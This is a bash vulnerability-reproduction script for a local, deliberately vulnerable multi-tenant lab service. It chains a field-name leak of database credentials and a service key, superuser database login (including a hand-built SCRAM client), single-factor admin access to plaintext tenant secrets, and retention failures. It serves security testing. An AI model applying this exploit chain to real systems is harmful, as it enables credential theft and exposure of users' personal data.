#!/usr/bin/env bash
# main（脆弱構成）で4つの構造要因を再現する。127.0.0.1 上の自分のラボ以外には実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-25160}"
DB_PORT="${LAB_DB_PORT:-25161}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-d226-cx-lab" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-d226-cx-lab did not become ready on ${BASE_URL} (another service may be using the port)" >&2
  exit 1
fi

profile() {
  # $1=site_key $2=visitor_id $3=fields $4=output file -> prints HTTP status
  curl -s -G -m 5 -o "$4" -w '%{http_code}' "${BASE_URL}/public/v1/profile" \
    --data-urlencode "site_key=$1" --data-urlencode "visitor_id=$2" --data-urlencode "fields=$3"
}

echo "=== [1] Public path: internal processing resolves caller-chosen field names against runtime config ==="
st_ok="$(profile pk_demo_alpha v-1001 'segment,rank' "$TMP_DIR/ok.json")"
st_leak="$(profile pk_demo_alpha v-1001 'runtime.database_url,runtime.admin_database_url,runtime.service_key' "$TMP_DIR/leak.json")"
st_pii="$(profile pk_demo_alpha v-1001 'full_name,email,phone,address' "$TMP_DIR/pii.json")"
st_cross="$(profile pk_demo_bravo v-1001 'segment,rank' "$TMP_DIR/cross.json")"

python3 - "$st_ok" "$st_leak" "$st_pii" "$st_cross" "$TMP_DIR" <<'PY'
import json, pathlib, sys
st_ok, st_leak, st_pii, st_cross, tmp = sys.argv[1:6]
tmp = pathlib.Path(tmp)
if st_ok != "200" or json.loads((tmp / "ok.json").read_text())["data"] != {"segment": "loyal", "rank": "gold"}:
    sys.exit("FAIL: expected normal public profile lookup to work on vulnerable main")
if st_leak != "200":
    sys.exit(f"FAIL: expected runtime field lookup to return 200, got {st_leak}")
leak = json.loads((tmp / "leak.json").read_text())["data"]
dsn = leak.get("runtime.database_url") or ""
key = leak.get("runtime.service_key") or ""
if not dsn.startswith("postgresql://") or not key.startswith("svc_demo_"):
    sys.exit(f"FAIL: expected DB connection string and service key to leak, got {leak}")
(tmp / "leaked_dsn.txt").write_text(dsn)
(tmp / "leaked_key.txt").write_text(key)
pii = json.loads((tmp / "pii.json").read_text())["data"]
if st_pii != "200" or pii.get("email") != "taro.yamada@example.invalid" or pii.get("phone") != "090-0000-0011":
    sys.exit(f"FAIL: expected end-user PII to be readable via public path, got {st_pii} {pii}")
cross = json.loads((tmp / "cross.json").read_text())
if st_cross != "200" or cross.get("data") != {"segment": "loyal", "rank": "gold"}:
    sys.exit(f"FAIL: expected cross-tenant visitor lookup to succeed, got {st_cross} {cross}")
print("REPRODUCED [1]: public path leaked the DB connection string + internal service key, end-user PII, and another tenant's visitor.")
PY

echo "=== [2] Leaked connection credentials: shared SUPERUSER role, password-authenticated over the network and via the published DB port ==="
leaked_dsn="$(cat "$TMP_DIR/leaked_dsn.txt")"
# (a) api コンテナから、漏れた接続文字列そのものでネットワーク越しに接続する（db:5432 は scram-sha-256 でパスワードを検証する）
db_out="$(docker compose exec -T -e LEAKED_DSN="$leaked_dsn" api python3 - <<'PY'
import os, sys, urllib.parse, psycopg
dsn = os.environ["LEAKED_DSN"]
u = urllib.parse.urlsplit(dsn)
if u.hostname in ("127.0.0.1", "localhost", None):
    sys.exit("FAIL: leaked DSN must point at the DB over the network")
with psycopg.connect(dsn, connect_timeout=5) as conn:
    row = conn.execute(
        "SELECT rolsuper, (SELECT count(*) FROM integration_credentials), (SELECT count(*) FROM end_user_profiles) "
        "FROM pg_roles WHERE rolname = current_user"
    ).fetchone()
# 同じロールでもパスワードが違えば拒否される（＝上の成功は漏れたパスワードによるもの）
bad = u._replace(netloc=f"{u.username}:wrong_password_probe@{u.hostname}:{u.port or 5432}").geturl()
try:
    psycopg.connect(bad, connect_timeout=5).close()
    sys.exit("FAIL: DB accepted a wrong password, so the leaked password is not what authenticated")
except psycopg.OperationalError as e:
    if "password authentication failed" not in str(e):
        sys.exit(f"FAIL: wrong password was rejected for an unexpected reason: {type(e).__name__}")
print("%s|%s|%s" % ("t" if row[0] else "f", row[1], row[2]))
PY
)"
if [[ "$db_out" != "t|4|5" ]]; then
  echo "FAIL: expected leaked DSN to authenticate as SUPERUSER and read 4 credentials / 5 profiles, got '${db_out}'" >&2
  exit 1
fi
echo "REPRODUCED [2a]: leaked DSN authenticated over the network (wrong password rejected); role is SUPERUSER and reads 4 credentials / 5 profiles."

# (b) ホストから公開ポートへ、漏れたユーザー名とパスワードで SCRAM-SHA-256 認証して照会する（標準ライブラリのみ）
python3 - "$DB_PORT" "$TMP_DIR/leaked_dsn.txt" <<'PY'
import base64, hashlib, hmac, os, pathlib, socket, struct, sys, urllib.parse

port = int(sys.argv[1])
u = urllib.parse.urlsplit(pathlib.Path(sys.argv[2]).read_text().strip())
user, password, dbname = urllib.parse.unquote(u.username), urllib.parse.unquote(u.password), u.path.lstrip("/")

def recv_exact(s, n):
    buf = b""
    while len(buf) < n:
        chunk = s.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("connection closed by server")
        buf += chunk
    return buf

def recv_msg(s):
    t = recv_exact(s, 1)
    (ln,) = struct.unpack("!I", recv_exact(s, 4))
    return t, recv_exact(s, ln - 4)

def send_msg(s, t, payload):
    s.sendall(t + struct.pack("!I", len(payload) + 4) + payload)

def error_code(body):
    for f in body.split(b"\0"):
        if f[:1] == b"C":
            return f[1:].decode()
    return "?"

def connect_and_query(pw, sql=None):
    """戻り値: ("ok", 行) / ("error", SQLSTATE) / ("no_password_check", None)"""
    s = socket.create_connection(("127.0.0.1", port), timeout=5)
    try:
        params = f"user\0{user}\0database\0{dbname}\0\0".encode()
        s.sendall(struct.pack("!II", len(params) + 8, 196608) + params)
        cnonce = base64.b64encode(os.urandom(18)).decode()
        client_first_bare = f"n=,r={cnonce}"
        client_final = None
        server_sig = None
        while True:
            t, body = recv_msg(s)
            if t == b"E":
                return "error", error_code(body)
            if t != b"R":
                continue
            (code,) = struct.unpack("!I", body[:4])
            if code == 0:  # AuthenticationOk
                if client_final is None:
                    return "no_password_check", None
                break
            if code == 10:  # SASL
                if b"SCRAM-SHA-256\0" not in body[4:]:
                    return "error", "no-scram"
                first = ("n,," + client_first_bare).encode()
                send_msg(s, b"p", b"SCRAM-SHA-256\0" + struct.pack("!I", len(first)) + first)
            elif code == 11:  # SASLContinue
                server_first = body[4:].decode()
                attrs = dict(x.split("=", 1) for x in server_first.split(","))
                if not attrs["r"].startswith(cnonce):
                    return "error", "bad-nonce"
                salted = hashlib.pbkdf2_hmac("sha256", pw.encode(), base64.b64decode(attrs["s"]), int(attrs["i"]))
                client_key = hmac.new(salted, b"Client Key", hashlib.sha256).digest()
                stored_key = hashlib.sha256(client_key).digest()
                without_proof = f"c=biws,r={attrs['r']}"
                auth_msg = f"{client_first_bare},{server_first},{without_proof}".encode()
                sig = hmac.new(stored_key, auth_msg, hashlib.sha256).digest()
                proof = bytes(a ^ b for a, b in zip(client_key, sig))
                server_key = hmac.new(salted, b"Server Key", hashlib.sha256).digest()
                server_sig = base64.b64encode(hmac.new(server_key, auth_msg, hashlib.sha256).digest()).decode()
                client_final = f"{without_proof},p={base64.b64encode(proof).decode()}"
                send_msg(s, b"p", client_final.encode())
            elif code == 12:  # SASLFinal：サーバー側の署名も検証する
                if body[4:].decode() != f"v={server_sig}":
                    return "error", "bad-server-signature"
            else:
                return "error", f"auth-method-{code}"
        while True:
            t, body = recv_msg(s)
            if t == b"E":
                return "error", error_code(body)
            if t == b"Z":
                break
        row = None
        if sql:
            send_msg(s, b"Q", sql.encode() + b"\0")
            while True:
                t, body = recv_msg(s)
                if t == b"E":
                    return "error", error_code(body)
                if t == b"D":
                    (n,) = struct.unpack("!H", body[:2])
                    pos, row = 2, []
                    for _ in range(n):
                        (ln,) = struct.unpack("!i", body[pos:pos + 4])
                        pos += 4
                        row.append(None if ln < 0 else body[pos:pos + ln].decode())
                        pos += max(ln, 0)
                if t == b"Z":
                    break
        send_msg(s, b"X", b"")
        return "ok", row
    finally:
        s.close()

try:
    bad = connect_and_query("wrong_password_probe")
    good = connect_and_query(password, "SELECT rolsuper, (SELECT count(*) FROM integration_credentials) FROM pg_roles WHERE rolname = current_user")
except OSError as e:
    sys.exit(f"FAIL: expected DB port {port} to be reachable from host ({e})")
if bad != ("error", "28P01"):
    sys.exit(f"FAIL: expected wrong password to be rejected with 28P01 on host port {port}, got {bad}")
if good != ("ok", ["t", "4"]):
    sys.exit(f"FAIL: expected leaked password to authenticate as SUPERUSER via host port {port}, got {good}")
print(f"REPRODUCED [2b]: from the host, the leaked password passed SCRAM-SHA-256 on published port {port} (wrong password -> 28P01) and read 4 credentials as SUPERUSER.")
PY

echo "=== [3] Admin console: leaked internal key alone opens it, secrets in plaintext, no audit trail ==="
pre_audit="$(docker compose exec -T db psql -U postgres -d lab_cx -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
leaked_key="$(cat "$TMP_DIR/leaked_key.txt")"
st_svc="$(curl -s -m 5 -o "$TMP_DIR/adm_svc.json" -w '%{http_code}' -H "X-Lab-Service-Key: ${leaked_key}" "${BASE_URL}/admin/integrations")"
st_nootp="$(curl -s -m 5 -o "$TMP_DIR/adm_nootp.json" -w '%{http_code}' -H "Authorization: Bearer tok_operator_demo_01" "${BASE_URL}/admin/integrations")"
st_disabled="$(curl -s -m 5 -o /dev/null -w '%{http_code}' -H "Authorization: Bearer tok_operator_demo_02" "${BASE_URL}/admin/integrations")"
python3 - "$st_svc" "$st_nootp" "$st_disabled" "$TMP_DIR/adm_svc.json" "$TMP_DIR/adm_nootp.json" <<'PY'
import json, pathlib, sys
st_svc, st_nootp, st_disabled, p_svc, p_nootp = sys.argv[1:6]
if st_svc != "200" or st_nootp != "200" or st_disabled != "200":
    sys.exit(f"FAIL: expected single-factor admin access to succeed (svc={st_svc}, no_otp={st_nootp}, disabled={st_disabled})")
body = pathlib.Path(p_svc).read_text()
items = json.loads(body)["items"]
if "sk_demo_alpha_mail_7f3a9c21" not in body or len(items) != 4:
    sys.exit("FAIL: expected plaintext integration secrets of all tenants")
print(f"REPRODUCED [3]: leaked service key, token without OTP, and a disabled operator all opened the admin console ({len(items)} plaintext secrets).")
PY
post_audit="$(docker compose exec -T db psql -U postgres -d lab_cx -t -A -c "SELECT count(*) FROM admin_audit_logs;")"
if [[ "$post_audit" != "$pre_audit" ]]; then
  echo "FAIL: expected no admin audit rows on vulnerable main (pre=${pre_audit}, post=${post_audit})" >&2
  exit 1
fi
echo "REPRODUCED [3]: admin_audit_logs gained 0 rows for 3 admin requests."

echo "=== [4] Retention: data of terminated tenants is kept (manual deletion only) ==="
counts() {
  docker compose exec -T db psql -U postgres -d lab_cx -t -A -F '|' -c \
    "SELECT (SELECT count(*) FROM end_user_profiles WHERE tenant_id=$1), (SELECT count(*) FROM integration_credentials WHERE tenant_id=$1), (SELECT count(*) FROM cached_events WHERE tenant_id=$1);"
}
t3="$(counts 3)"
st_t3="$(profile pk_demo_charlie v-3001 'email' "$TMP_DIR/t3.json")"
if [[ "$t3" != "2|1|1" || "$st_t3" != "200" ]] || ! grep -q 'jiro.takahashi@example.invalid' "$TMP_DIR/t3.json"; then
  echo "FAIL: expected terminated tenant 3 data to remain and be served (counts=${t3}, status=${st_t3})" >&2
  exit 1
fi
st_term="$(curl -s -m 5 -o "$TMP_DIR/term.json" -w '%{http_code}' -X POST \
  -H "Authorization: Bearer tok_operator_demo_01" -H "X-Lab-OTP: 424242" "${BASE_URL}/admin/tenants/2/terminate")"
t2="$(counts 2)"
if [[ "$st_term" != "200" || "$t2" != "1|2|1" ]]; then
  echo "FAIL: expected terminate to succeed while tenant 2 data remains (status=${st_term}, counts=${t2})" >&2
  exit 1
fi
echo "REPRODUCED [4]: terminated tenant 3 still holds profiles|credentials|cache=${t3}; terminating tenant 2 left ${t2}."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
